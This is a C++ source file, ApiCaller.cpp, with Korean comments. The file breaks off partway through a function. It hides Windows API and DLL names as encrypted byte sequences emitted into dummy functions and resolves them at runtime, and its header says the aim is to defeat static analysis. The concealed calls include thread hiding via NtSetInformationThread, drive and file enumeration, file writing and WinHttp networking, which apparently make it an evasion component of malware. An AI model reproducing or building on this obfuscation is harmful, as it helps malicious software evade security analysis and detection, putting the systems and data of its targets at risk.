//******************************************************************************/
//*  Program : ApiCaller.cpp
//*  Purpose : API 호출을 capsule 하여 정적분석을 어렵게 한다.
//*				Good Luck!!!
//*  Compile : Microsoft Visual C++ 2008										
//*  Version : 01.00.00															
//* -----------------------------------------------------------------------------
//*	Change History																
//*	Rev		Date			Reason												
//*	Rev.01	2016-02-24		New				PGH
//*	
//*																				
//*																				
//******************************************************************************/


#include "StdAfx.h"
#include "ApiCaller.h"

#include "CryString.h"




__declspec(naked, noinline)
void	KERNEL32()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xd3};__asm {__emit 0x9a};
	__asm {__emit 0x5d};__asm {__emit 0x10};__asm {__emit 0xc1};__asm {__emit 0x19};__asm {__emit 0x44};
	__asm {__emit 0x10};__asm {__emit 0xca};__asm {__emit 0x19};__asm {__emit 0x53};__asm {__emit 0x10};
	__asm {__emit 0xc8};__asm {__emit 0x19};__asm {__emit 0x33};__asm {__emit 0x0};__asm {__emit 0x32};
	__asm {__emit 0x0};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};
}

__declspec(naked, noinline)
void	NTDLL()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xd1};__asm {__emit 0x9a};
	__asm {__emit 0x78};__asm {__emit 0x10};__asm {__emit 0xf0};__asm {__emit 0x19};__asm {__emit 0x72};
	__asm {__emit 0x10};__asm {__emit 0xe8};__asm {__emit 0x19};__asm {__emit 0x7a};__asm {__emit 0x10};
	__asm {__emit 0xaa};__asm {__emit 0x19};__asm {__emit 0x72};__asm {__emit 0x10};__asm {__emit 0xe8};
	__asm {__emit 0x19};__asm {__emit 0x6c};__asm {__emit 0x0};__asm {__emit 0x8b};__asm {__emit 0xe5};
	__asm {__emit 0x5d};__asm {__emit 0xc3};
}


__declspec(naked, noinline)
void	user32()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xcf};__asm {__emit 0x9a};
	__asm {__emit 0x63};__asm {__emit 0x10};__asm {__emit 0xf7};__asm {__emit 0x19};__asm {__emit 0x73};
	__asm {__emit 0x10};__asm {__emit 0xf6};__asm {__emit 0x19};__asm {__emit 0x33};__asm {__emit 0x0};
	__asm {__emit 0x32};__asm {__emit 0x0};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};
	__asm {__emit 0xc3};
}

__declspec(naked, noinline)
void	Winhttp()			//. Winhttp
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xcd};__asm {__emit 0x9a};
	__asm {__emit 0x41};__asm {__emit 0x10};__asm {__emit 0xed};__asm {__emit 0x19};__asm {__emit 0x78};
	__asm {__emit 0x10};__asm {__emit 0xec};__asm {__emit 0x19};__asm {__emit 0x62};__asm {__emit 0x10};
	__asm {__emit 0xf0};__asm {__emit 0x19};__asm {__emit 0x70};__asm {__emit 0x0};__asm {__emit 0x8b};
	__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};
}




//. 함수이름을 나타내는Fn 이 붙은 것들은 다 아스키표현으로 문자렬을 떨군것들이다.
__declspec(naked, noinline)
void	FnCreateThread()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xcf};__asm {__emit 0x9a};
	__asm {__emit 0x55};__asm {__emit 0x62};__asm {__emit 0xe1};__asm {__emit 0x78};__asm {__emit 0x62};
	__asm {__emit 0x75};__asm {__emit 0xd0};__asm {__emit 0x71};__asm {__emit 0x72};__asm {__emit 0x65};
	__asm {__emit 0x61};__asm {__emit 0x64};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};
	__asm {__emit 0xc3};
}

__declspec(naked, noinline)
void	FnNtSetInformationThread()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xd5};__asm {__emit 0x9a};
	__asm {__emit 0x58};__asm {__emit 0x64};__asm {__emit 0xd7};__asm {__emit 0x7c};__asm {__emit 0x62};
	__asm {__emit 0x59};__asm {__emit 0xea};__asm {__emit 0x7f};__asm {__emit 0x79};__asm {__emit 0x62};
	__asm {__emit 0xe9};__asm {__emit 0x78};__asm {__emit 0x62};__asm {__emit 0x79};__asm {__emit 0xeb};
	__asm {__emit 0x77};__asm {__emit 0x42};__asm {__emit 0x78};__asm {__emit 0xf6};__asm {__emit 0x7c};
	__asm {__emit 0x61};__asm {__emit 0x64};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};
	__asm {__emit 0xc3};
}

__declspec(naked, noinline)
void	FnGetFileSizeEx()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xce};__asm {__emit 0x9a};
	__asm {__emit 0x51};__asm {__emit 0x75};__asm {__emit 0xf0};__asm {__emit 0x5f};__asm {__emit 0x7f};
	__asm {__emit 0x7c};__asm {__emit 0xe1};__asm {__emit 0x4a};__asm {__emit 0x7f};__asm {__emit 0x6a};
	__asm {__emit 0xe1};__asm {__emit 0x5c};__asm {__emit 0x78};__asm {__emit 0x8b};__asm {__emit 0xe5};
	__asm {__emit 0x5d};__asm {__emit 0xc3};
}

__declspec(naked, noinline)
void	FnFindFirstFileW()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xcd};__asm {__emit 0x9a};
	__asm {__emit 0x50};__asm {__emit 0x79};__asm {__emit 0xea};__asm {__emit 0x7d};__asm {__emit 0x50};
	__asm {__emit 0x79};__asm {__emit 0xf6};__asm {__emit 0x6a};__asm {__emit 0x62};__asm {__emit 0x56};
	__asm {__emit 0xed};__asm {__emit 0x75};__asm {__emit 0x65};__asm {__emit 0x57};__asm {__emit 0x8b};
	__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};
}


__declspec(naked, noinline)
void	FnFindNextFileW()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xce};__asm {__emit 0x9a};
	__asm {__emit 0x50};__asm {__emit 0x79};__asm {__emit 0xea};__asm {__emit 0x7d};__asm {__emit 0x58};
	__asm {__emit 0x75};__asm {__emit 0xfc};__asm {__emit 0x6d};__asm {__emit 0x50};__asm {__emit 0x79};
	__asm {__emit 0xe8};__asm {__emit 0x7c};__asm {__emit 0x57};__asm {__emit 0x8b};__asm {__emit 0xe5};
	__asm {__emit 0x5d};__asm {__emit 0xc3};
}

__declspec(naked, noinline)
void	FnFindClose()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xca};__asm {__emit 0x9a};
	__asm {__emit 0x50};__asm {__emit 0x79};__asm {__emit 0xea};__asm {__emit 0x7d};__asm {__emit 0x55};
	__asm {__emit 0x7c};__asm {__emit 0xeb};__asm {__emit 0x6a};__asm {__emit 0x65};__asm {__emit 0x8b};
	__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};
}

__declspec(naked, noinline)
void	FnIsWindow()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xcb};__asm {__emit 0x9a};
	__asm {__emit 0x5f};__asm {__emit 0x63};__asm {__emit 0xd3};__asm {__emit 0x70};__asm {__emit 0x6e};
	__asm {__emit 0x64};__asm {__emit 0x6f};__asm {__emit 0x77};__asm {__emit 0x8b};__asm {__emit 0xe5};
	__asm {__emit 0x5d};__asm {__emit 0xc3};
}


__declspec(naked, noinline)
void	FnPostMessageW()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xcf};__asm {__emit 0x9a};
	__asm {__emit 0x46};__asm {__emit 0x7f};__asm {__emit 0xf7};__asm {__emit 0x6d};__asm {__emit 0x5b};
	__asm {__emit 0x75};__asm {__emit 0xf7};__asm {__emit 0x6a};__asm {__emit 0x61};__asm {__emit 0x67};
	__asm {__emit 0x65};__asm {__emit 0x57};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};
	__asm {__emit 0xc3};
}

__declspec(naked, noinline)
void	FnSendMessageW()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xcf};__asm {__emit 0x9a};
	__asm {__emit 0x45};__asm {__emit 0x75};__asm {__emit 0xea};__asm {__emit 0x7d};__asm {__emit 0x5b};
	__asm {__emit 0x75};__asm {__emit 0xf7};__asm {__emit 0x6a};__asm {__emit 0x61};__asm {__emit 0x67};
	__asm {__emit 0x65};__asm {__emit 0x57};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};
	__asm {__emit 0xc3};
}


__declspec(naked, noinline)
void	FnGetTickCount()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xcf};__asm {__emit 0x9a};
	__asm {__emit 0x51};__asm {__emit 0x75};__asm {__emit 0xf0};__asm {__emit 0x4d};__asm {__emit 0x7f};
	__asm {__emit 0x73};__asm {__emit 0xef};__asm {__emit 0x5a};__asm {__emit 0x6f};__asm {__emit 0x75};
	__asm {__emit 0x6e};__asm {__emit 0x74};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};
	__asm {__emit 0xc3};
}


__declspec(naked, noinline)
void	FnGetCurrentThread()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xd3};__asm {__emit 0x9a};
	__asm {__emit 0x51};__asm {__emit 0x75};__asm {__emit 0xf0};__asm {__emit 0x5a};__asm {__emit 0x63};
	__asm {__emit 0x62};__asm {__emit 0xf6};__asm {__emit 0x7c};__asm {__emit 0x78};__asm {__emit 0x64};
	__asm {__emit 0xd0};__asm {__emit 0x71};__asm {__emit 0x72};__asm {__emit 0x65};__asm {__emit 0x61};
	__asm {__emit 0x64};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};

}


__declspec(naked, noinline)
void	FnFindWindowW()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xc8};__asm {__emit 0x9a};
	__asm {__emit 0x50};__asm {__emit 0x79};__asm {__emit 0xea};__asm {__emit 0x7d};__asm {__emit 0x41};
	__asm {__emit 0x79};__asm {__emit 0xea};__asm {__emit 0x7d};__asm {__emit 0x6f};__asm {__emit 0x77};
	__asm {__emit 0x57};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};

}

__declspec(naked, noinline)
void	FnCloseHandle()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xc8};__asm {__emit 0x9a};
	__asm {__emit 0x55};__asm {__emit 0x7c};__asm {__emit 0xeb};__asm {__emit 0x6a};__asm {__emit 0x73};
	__asm {__emit 0x58};__asm {__emit 0xe5};__asm {__emit 0x77};__asm {__emit 0x64};__asm {__emit 0x6c};
	__asm {__emit 0x65};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};

}


__declspec(naked, noinline)
void	FnCreateFileW()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xc8};__asm {__emit 0x9a};
	__asm {__emit 0x55};__asm {__emit 0x62};__asm {__emit 0xe1};__asm {__emit 0x78};__asm {__emit 0x62};
	__asm {__emit 0x75};__asm {__emit 0xc2};__asm {__emit 0x70};__asm {__emit 0x6c};__asm {__emit 0x65};
	__asm {__emit 0x57};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};

}


__declspec(naked, noinline)
void	FnSetFilePointer()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xcd};__asm {__emit 0x9a};
	__asm {__emit 0x45};__asm {__emit 0x75};__asm {__emit 0xf0};__asm {__emit 0x5f};__asm {__emit 0x7f};
	__asm {__emit 0x7c};__asm {__emit 0xe1};__asm {__emit 0x49};__asm {__emit 0x79};__asm {__emit 0x79};
	__asm {__emit 0xea};__asm {__emit 0x6d};__asm {__emit 0x65};__asm {__emit 0x72};__asm {__emit 0x8b};
	__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};
}


__declspec(naked, noinline)
void	FnWriteFile()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xca};__asm {__emit 0x9a};
	__asm {__emit 0x41};__asm {__emit 0x62};__asm {__emit 0xed};__asm {__emit 0x6d};__asm {__emit 0x73};
	__asm {__emit 0x56};__asm {__emit 0xed};__asm {__emit 0x75};__asm {__emit 0x65};__asm {__emit 0x8b};
	__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};
}

__declspec(naked, noinline)
void	FnGetLogicalDrives()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xd3};__asm {__emit 0x9a};
	__asm {__emit 0x51};__asm {__emit 0x75};__asm {__emit 0xf0};__asm {__emit 0x55};__asm {__emit 0x79};
	__asm {__emit 0x77};__asm {__emit 0xed};__asm {__emit 0x7a};__asm {__emit 0x77};__asm {__emit 0x7c};
	__asm {__emit 0xc0};__asm {__emit 0x6b};__asm {__emit 0x69};__asm {__emit 0x76};__asm {__emit 0x65};
	__asm {__emit 0x73};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};

}


__declspec(naked, noinline)
void	FnGetDriveTypeW()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xce};__asm {__emit 0x9a};
	__asm {__emit 0x51};__asm {__emit 0x75};__asm {__emit 0xf0};__asm {__emit 0x5d};__asm {__emit 0x64};
	__asm {__emit 0x79};__asm {__emit 0xf2};__asm {__emit 0x7c};__asm {__emit 0x42};__asm {__emit 0x69};
	__asm {__emit 0xf4};__asm {__emit 0x7c};__asm {__emit 0x57};__asm {__emit 0x8b};__asm {__emit 0xe5};
	__asm {__emit 0x5d};__asm {__emit 0xc3};
}



__declspec(naked, noinline)
void	FnGetWindowTextW()		//. GetWindowTextW
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xcd};__asm {__emit 0x9a};
	__asm {__emit 0x51};__asm {__emit 0x75};__asm {__emit 0xf0};__asm {__emit 0x4e};__asm {__emit 0x7f};
	__asm {__emit 0x7e};__asm {__emit 0xe0};__asm {__emit 0x76};__asm {__emit 0x61};__asm {__emit 0x44};
	__asm {__emit 0xe1};__asm {__emit 0x61};__asm {__emit 0x74};__asm {__emit 0x57};__asm {__emit 0x8b};
	__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};
}


__declspec(naked, noinline)
void	FnWinHttpOpen()			//. _T("WinHttpOpen")
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xc8};__asm {__emit 0x9a};
	__asm {__emit 0x41};__asm {__emit 0x79};__asm {__emit 0xea};__asm {__emit 0x51};__asm {__emit 0x62};
	__asm {__emit 0x64};__asm {__emit 0xf4};__asm {__emit 0x56};__asm {__emit 0x70};__asm {__emit 0x65};
	__asm {__emit 0x6e};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};

}

__declspec(naked, noinline)
void	FnWinHttpCrackUrl()		//. _T("WinHttpCrackUrl")
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xcc};__asm {__emit 0x9a};
	__asm {__emit 0x41};__asm {__emit 0x79};__asm {__emit 0xea};__asm {__emit 0x51};__asm {__emit 0x62};
	__asm {__emit 0x64};__asm {__emit 0xf4};__asm {__emit 0x5a};__asm {__emit 0x64};__asm {__emit 0x71};
	__asm {__emit 0xe7};__asm {__emit 0x72};__asm {__emit 0x55};__asm {__emit 0x72};__asm {__emit 0x6c};
	__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};
}

__declspec(naked, noinline)
void	FnWinHttpConnect()		//. _T("WinHttpConnect")
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xcd};__asm {__emit 0x9a};
	__asm {__emit 0x41};__asm {__emit 0x79};__asm {__emit 0xea};__asm {__emit 0x51};__asm {__emit 0x62};
	__asm {__emit 0x64};__asm {__emit 0xf4};__asm {__emit 0x5a};__asm {__emit 0x79};__asm {__emit 0x7e};
	__asm {__emit 0xea};__asm {__emit 0x7c};__asm {__emit 0x63};__asm {__emit 0x74};__asm {__emit 0x8b};
	__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};
}


__declspec(naked, noinline)
void	FnWinHttpOpenRequest()		//. _T("WinHttpOpenRequest")
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xd1};__asm {__emit 0x9a};
	__asm {__emit 0x41};__asm {__emit 0x79};__asm {__emit 0xea};__asm {__emit 0x51};__asm {__emit 0x62};
	__asm {__emit 0x64};__asm {__emit 0xf4};__asm {__emit 0x56};__asm {__emit 0x66};__asm {__emit 0x75};
	__asm {__emit 0xea};__asm {__emit 0x4b};__asm {__emit 0x73};__asm {__emit 0x61};__asm {__emit 0xf1};
	__asm {__emit 0x7c};__asm {__emit 0x73};__asm {__emit 0x74};__asm {__emit 0x8b};__asm {__emit 0xe5};
	__asm {__emit 0x5d};__asm {__emit 0xc3};
}


__declspec(naked, noinline)
void	FnWinHttpSendRequest()		//. _T("WinHttpSendRequest")
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xd1};__asm {__emit 0x9a};
	__asm {__emit 0x41};__asm {__emit 0x79};__asm {__emit 0xea};__asm {__emit 0x51};__asm {__emit 0x62};
	__asm {__emit 0x64};__asm {__emit 0xf4};__asm {__emit 0x4a};__asm {__emit 0x73};__asm {__emit 0x7e};
	__asm {__emit 0xe0};__asm {__emit 0x4b};__asm {__emit 0x73};__asm {__emit 0x61};__asm {__emit 0xf1};
	__asm {__emit 0x7c};__asm {__emit 0x73};__asm {__emit 0x74};__asm {__emit 0x8b};__asm {__emit 0xe5};
	__asm {__emit 0x5d};__asm {__emit 0xc3};
}

__declspec(naked, noinline)
void	FnWinHttpReceiveResponse()		//. _T("WinHttpReceiveResponse")
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xd5};__asm {__emit 0x9a};
	__asm {__emit 0x41};__asm {__emit 0x79};__asm {__emit 0xea};__asm {__emit 0x51};__asm {__emit 0x62};
	__asm {__emit 0x64};__asm {__emit 0xf4};__asm {__emit 0x4b};__asm {__emit 0x73};__asm {__emit 0x73};
	__asm {__emit 0xe1};__asm {__emit 0x70};__asm {__emit 0x60};__asm {__emit 0x75};__asm {__emit 0xd6};
	__asm {__emit 0x7c};__asm {__emit 0x65};__asm {__emit 0x60};__asm {__emit 0xeb};__asm {__emit 0x77};
	__asm {__emit 0x73};__asm {__emit 0x65};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};
	__asm {__emit 0xc3};
}


__declspec(naked, noinline)
void	FnWinHttpCloseHandle()		//._T("WinHttpCloseHandle")
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xd1};__asm {__emit 0x9a};
	__asm {__emit 0x41};__asm {__emit 0x79};__asm {__emit 0xea};__asm {__emit 0x51};__asm {__emit 0x62};
	__asm {__emit 0x64};__asm {__emit 0xf4};__asm {__emit 0x5a};__asm {__emit 0x7a};__asm {__emit 0x7f};
	__asm {__emit 0xf7};__asm {__emit 0x7c};__asm {__emit 0x5e};__asm {__emit 0x71};__asm {__emit 0xea};
	__asm {__emit 0x7d};__asm {__emit 0x6c};__asm {__emit 0x65};__asm {__emit 0x8b};__asm {__emit 0xe5};
	__asm {__emit 0x5d};__asm {__emit 0xc3};
}

//////////////////////////////////////////////////////////////////////////
//////////////////////////////////////////////////////////////////////////

#pragma comment(lib, "Winhttp.lib")

//////////////////////////////////////////////////////////////////////////
//////////////////////////////////////////////////////////////////////////

CApiCaller::CApiCaller(void)
{
	m_pGetModuleHandle = GetModuleHandle;
	m_pGetProcAddress = GetProcAddress;

	m_pCreateThread				= 0;
	m_pNtSetInformationThread	= 0;
	m_pGetFileSizeEx			= 0;
	m_pFindFirstFileW			= 0;
	m_pFindNextFileW			= 0;
	m_pFindClose				= 0;
	m_pIsWindow					= 0;
	m_pPostMessageW				= 0;
	m_pSendMessageW				= 0;
	m_pGetTickCount				= 0;
	m_pGetCurrentThread			= 0;
	m_pFindWindowW				= 0;
	m_pCloseHandle				= 0;
	m_pCreateFileW				= 0;
	m_pSetFilePointer			= 0;
	m_pWriteFile				= 0;
	m_pGetLogicalDrives			= 0;
	m_pGetDriveTypeW			= 0;
	m_pGetWindowTextW			= 0;

	m_pWinHttpOpen				= 0;
	m_pWinHttpCrackUrl			= 0;
	m_pWinHttpConnect			= 0;
	m_pWinHttpOpenRequest		= 0;
	m_pWinHttpSendRequest		= 0;
	m_pWinHttpReceiveResponse	= 0;
	m_pWinHttpCloseHandle		= 0;
}

CApiCaller::~CApiCaller(void)
{
}

CApiCaller& GetAPICaller()
{
	static CApiCaller	g_Caller;
	return g_Caller;
}


//.*=================================================================================
//.Func: MyGetModuleHandle
//.Desc: 모듈핸들을 얻는다.
//.
HMODULE CApiCaller::MyGetModuleHandle( LPCTSTR lpModuleName)
{
	return (*m_pGetModuleHandle)(lpModuleName);
}

//.*=================================================================================
//.Func: MyGetProcAddress
//.Desc: 현재 함수의 주소를 돌린다.
//.
FARPROC CApiCaller::MyGetProcAddress(HMODULE hModule,LPCSTR lpProcName )
{
	return (*m_pGetProcAddress)(hModule, lpProcName);
}

//.*=================================================================================
//.Func: CreateThread
//.Desc:
//.
HANDLE CApiCaller::CreateThread(
								LPSECURITY_ATTRIBUTES	lpThreadAttributes, 
								SIZE_T					dwStackSize,
								LPTHREAD_START_ROUTINE	lpStartAddress,
								LPVOID					lpParameter,
								DWORD					dwCreationFlags,
								LPDWORD					lpThreadId)
{
	HANDLE hRet = 0;
	if (m_pCreateThread == 0)
	{
		gCryString(KERNEL32);
		HMODULE hKernel32 = MyGetModuleHandle((LPCTSTR)g_strKERNEL32);

		gCryString(FnCreateThread);
		m_pCreateThread = (pCreateThread)MyGetProcAddress(hKernel32, (char*)g_strFnCreateThread);
	}
	hRet = (*m_pCreateThread)(lpThreadAttributes, dwStackSize, lpStartAddress, lpParameter, dwCreationFlags, lpThreadId);

	return hRet;
}


//.*=================================================================================
//.Func: NtSetInformationThread
//.Desc:
//.
NTSTATUS CApiCaller::NtSetInformationThread(HANDLE a, UINT b, PVOID c, ULONG d)
{
	NTSTATUS ntStatus;

	if (m_pNtSetInformationThread == 0)
	{
		gCryString(NTDLL);
		HMODULE hNtdll = MyGetModuleHandle((LPCTSTR)g_strNTDLL);

		gCryString(FnNtSetInformationThread);
		m_pNtSetInformationThread = (TNtSetInformationThread)MyGetProcAddress(hNtdll, (char*)g_strFnNtSetInformationThread);
	}

	ntStatus = (*m_pNtSetInformationThread)(a, b, c, d);

	return ntStatus;
}

//.*=================================================================================
//.Func: GetFileSizeEx
//.Desc:
//.
BOOL CApiCaller::GetFileSizeEx(HANDLE hFile,PLARGE_INTEGER lpFileSize)
{
	BOOL bRet = FALSE;

	if (m_pGetFileSizeEx == 0)
	{
		gCryString(KERNEL32);
		HMODULE hKernel32 = MyGetModuleHandle((LPCTSTR)g_strKERNEL32);

		gCryString(FnGetFileSizeEx);
		m_pGetFileSizeEx = (pGetFileSizeEx)MyGetProcAddress(hKernel32, (char*)g_strFnGetFileSizeEx);
	}

	bRet = (*m_pGetFileSizeEx)(hFile,lpFileSize);

	return bRet;
}

//.*=================================================================================
//.Func: FindFirstFile
//.Desc:
//.
HANDLE CApiCaller::FindFirstFile(LPCTSTR lpFileName,LPWIN32_FIND_DATA lpFindFileData)
{
	HANDLE hRet = 0;

	if (m_pFindFirstFileW == 0)
	{
		gCryString(KERNEL32);
		HMODULE hKernel32 = MyGetModuleHandle((LPCTSTR)g_strKERNEL32);

		gCryString(FnFindFirstFileW);
		m_pFindFirstFileW = (pFindFirstFileW)MyGetProcAddress(hKernel32, (char*)g_strFnFindFirstFileW);
	}

	hRet = (*m_pFindFirstFileW)(lpFileName,lpFindFileData);

	return hRet;
}

//.*=================================================================================
//.Func: FindNextFile
//.Desc:
//.
BOOL CApiCaller::FindNextFile(HANDLE hFindFile, LPWIN32_FIND_DATA lpFindFileData)
{
	BOOL bRet = FALSE;

	if (m_pFindNextFileW == 0)
	{
		gCryString(KERNEL32);
		HMODULE hKernel32 = MyGetModuleHandle((LPCTSTR)g_strKERNEL32);

		gCryString(FnFindNextFileW);
		m_pFindNextFileW = (pFindNextFileW)MyGetProcAddress(hKernel32, (char*)g_strFnFindNextFileW);
	}

	bRet = (*m_pFindNextFileW)(hFindFile, lpFindFileData);

	return bRet;
}

//.*=================================================================================
//.Func: FindClose
//.Desc:
//.
BOOL CApiCaller::FindClose(HANDLE hFindFile)
{
	BOOL bRet = FALSE;

	if (m_pFindClose == 0)
	{
		gCryString(KERNEL32);
		HMODULE hKernel32 = MyGetModuleHandle((LPCTSTR)g_strKERNEL32);

		gCryString(FnFindClose);
		m_pFindClose = (pFindClose)MyGetProcAddress(hKernel32, (char*)g_strFnFindClose);
	}

	bRet = (*m_pFindClose)(hFindFile);

	return bRet;
}

//.*=================================================================================
//.Func: IsWindow
//.Desc:
//.
BOOL CApiCaller::IsWindow(HWND hWnd)
{
	BOOL bRet = FALSE;

	if (m_pIsWindow == 0)
	{
		gCryString(user32);
		HMODULE hUser32 = MyGetModuleHandle((LPCTSTR)g_struser32);

		gCryString(FnIsWindow);
		m_pIsWindow = (pIsWindow)MyGetProcAddress(hUser32, (char*)g_strFnIsWindow);
	}

	bRet = (*m_pIsWindow)(hWnd);

	return bRet;
}

//.*=================================================================================
//.Func: PostMessageW
//.Desc:
//.
BOOL CApiCaller::PostMessageW(HWND hWnd,UINT Msg,WPARAM wParam,LPARAM lParam)
{
	BOOL bRet = FALSE;

	if (m_pPostMessageW == 0)
	{
		gCryString(user32);
		HMODULE hUser32 = MyGetModuleHandle((LPCTSTR)g_struser32);

		gCryString(FnPostMessageW);
		m_pPostMessageW = (pPostMessageW)MyGetProcAddress(hUser32, (char*)g_strFnPostMessageW);
	}

	bRet = (*m_pPostMessageW)(hWnd,Msg,wParam,lParam);

	return bRet;
}

//.*=================================================================================
//.Func: SendMessageW
//.Desc:
//.
LRESULT CApiCaller::SendMessageW(HWND hWnd, UINT Msg, WPARAM wParam,LPARAM lParam)
{
	LRESULT lResult = 0;

	if (m_pSendMessageW == 0)
	{
		gCryString(user32);
		HMODULE hUser32 = MyGetModuleHandle((LPCTSTR)g_struser32);

		gCryString(FnSendMessageW);
		m_pSendMessageW = (pSendMessageW)MyGetProcAddress(hUser32, (char*)g_strFnSendMessageW);
	}

	lResult = (*m_pSendMessageW)(hWnd,Msg,wParam,lParam);

	return lResult;
}

//.*=================================================================================
//.Func: SendMessageW
//.Desc:
//.
DWORD CApiCaller::GetTickCount()
{
	DWORD dwRet = 0;

	if (m_pGetTickCount == 0)
	{
		gCryString(KERNEL32);
		HMODULE hKernel32 = MyGetModuleHandle((LPCTSTR)g_strKERNEL32);

		gCryString(FnGetTickCount);
		m_pGetTickCount = (pGetTickCount)MyGetProcAddress(hKernel32, (char*)g_strFnGetTickCount);
	}

	dwRet = (*m_pGetTickCount)();

	return dwRet;
}

//.*=================================================================================
//.Func: GetCurrentThread
//.Desc:
//.
HANDLE CApiCaller::GetCurrentThread()
{
	HANDLE hRet = 0;

	if (m_pGetCurrentThread == 0)
	{
		gCryString(KERNEL32);
		HMODULE hKernel32 = MyGetModuleHandle((LPCTSTR)g_strKERNEL32);

		gCryString(FnGetCurrentThread);
		m_pGetCurrentThread = (pGetCurrentThread)MyGetProcAddress(hKernel32, (char*)g_strFnGetCurrentThread);
	}

	hRet = (*m_pGetCurrentThread)();

	return hRet;
}

//.*=================================================================================
//.Func: FindWindowW
//.Desc:
//.
HWND CApiCaller::FindWindowW(LPCWSTR lpClassName,LPCWSTR lpWindowName)
{
	HWND hWnd = 0;

	if (m_pFindWindowW == 0)
	{
		gCryString(user32);
		HMODULE hUser32 = MyGetModuleHandle((LPCTSTR)g_struser32);

		gCryString(FnFindWindowW);
		m_pFindWindowW = (pFindWindowW)MyGetProcAddress(hUser32, (char*)g_strFnFindWindowW);
	}

	hWnd = (*m_pFindWindowW)(lpClassName, lpWindowName);

	return hWnd;
}

//.*=================================================================================
//.Func: CloseHandle
//.Desc:
//.
BOOL CApiCaller::CloseHandle(HANDLE hObject)
{
	BOOL bRet = FALSE;

	if (m_pCloseHandle == 0)
	{
		gCryString(KERNEL32);
		HMODULE hKernel32 = MyGetModuleHandle((LPCTSTR)g_strKERNEL32);

		gCryString(FnCloseHandle);
		m_pCloseHandle = (pCloseHandle)MyGetProcAddress(hKernel32, (char*)g_strFnCloseHandle);
	}

	bRet = (*m_pCloseHandle)(hObject);

	return bRet;
}

//.*=================================================================================
//.Func: CreateFileW
//.Desc:
//.
HANDLE CApiCaller::CreateFileW(LPCWSTR lpFileName, DWORD dwDesiredAccess, DWORD dwShareMode, LPSECURITY_ATTRIBUTES lpSecurityAttributes,
